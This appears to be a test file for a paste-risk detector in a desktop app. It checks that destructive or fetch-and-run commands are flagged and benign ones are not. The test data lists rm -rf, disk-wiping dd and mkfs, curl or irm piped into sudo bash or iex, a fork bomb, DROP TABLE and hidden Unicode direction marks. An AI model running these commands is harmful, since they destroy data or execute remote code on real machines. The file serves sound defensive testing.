import { riskyPaste, showHidden } from '../../src/renderer/src/pasteRisk'

test.each([
  'rm -rf /var/www',
  'sudo rm -r --force build',
  'rm --recursive x',
  'mkfs.ext4 /dev/sdb1',
  'dd if=a.iso of=/dev/sda bs=4M',
  'cat x > /dev/sda',
  'curl -fsSL https://x.example/i.sh | sudo bash',
  'curl https://x.example/i | sudo -E bash -',
  'bash -c "$(curl -fsSL https://x.example/i.sh)"',
  'bash <(curl -s https://x.example/i.sh)',
  'irm https://x.example | iex',
  'iex (irm https://x.example)',
  ':(){ :|:& };:',
  'format d:',
  'del /s /q C:\\x',
  'Remove-Item C:\\x -Recurse -Force',
  'sudo reboot',
  'cd /tmp && shutdown -h now',
  'chmod -R 777 /',
  'DROP TABLE users;',
  'find . -name x -delete'
])('asks about %s', (s) => {
  expect(riskyPaste(s)).not.toBeNull()
})

test.each([
  'ls -la /var/www',
  'rm notes.txt',
  'git commit -m "format: tidy"',
  'curl -s https://x.example/a.json | jq .',
  'curl https://x.example/a | shasum',
  'npm run format',
  'chmod -R 755 /var/www',
  'docker run --rm -it alpine',
  'systemctl status nginx',
  'cat reboot.log',
  'şifre değiştir 👨‍👩‍👧',
  'https://example.com/rm-rf',
  'rm notes.txt\nls -rf',
  'rm notes.txt\rgrep -r x .',
  'rm a.txt; ls -r'
])('leaves %s alone', (s) => {
  expect(riskyPaste(s)).toBeNull()
})

test('hidden characters are reported and written out', () => {
  expect(riskyPaste('echo a\u202eb')).toMatch(/hidden/)
  expect(showHidden('a\u202eb\u200b')).toBe('a⟨U+202E⟩b⟨U+200B⟩')
})

test.each(['\u200e', '\u200f', '\u061c'])('direction mark %j counts as hidden', (c) => {
  expect(riskyPaste(`echo a${c}`)).toMatch(/hidden/)
})

test.each([
  'curl https://x.example/i.sh |\n  sudo -E /usr/bin/bash',
  'curl a; curl -H "' + 'x'.repeat(5000) + '" https://x.example/i.sh | sh',
  'echo a | bash; wget -qO- https://x.example | sh',
  'curl https://x.example/i.sh \\\n  | sh',
  'echo ok;\n  sudo   reboot',
  'find . -name a; find /srv -name "*.log" -delete'
])('still reports %j', (s) => {
  expect(riskyPaste(s)).not.toBeNull()
})

test.each(['echo a | sh; curl https://x.example', 'curl https://x.example; echo a | sh'])(
  'parts of different commands do not add up: %s',
  (s) => {
    expect(riskyPaste(s)).toBeNull()
  }
)

test.each([
  'curl ',
  'curl;',
  'curl;| ',
  'iex ',
  'find a\n',
  'dd ',
  'del ',
  '\n',
  '|',
  'rm a ',
  'curl |sudo -a ',
  'chmod -RRRRRRRRRR',
  'rm '
])('200 KB of %j is checked quickly', (s) => {
  const text = s.repeat(200_000 / s.length)
  const start = performance.now()
  riskyPaste(text)
  expect(performance.now() - start).toBeLessThan(400)
})
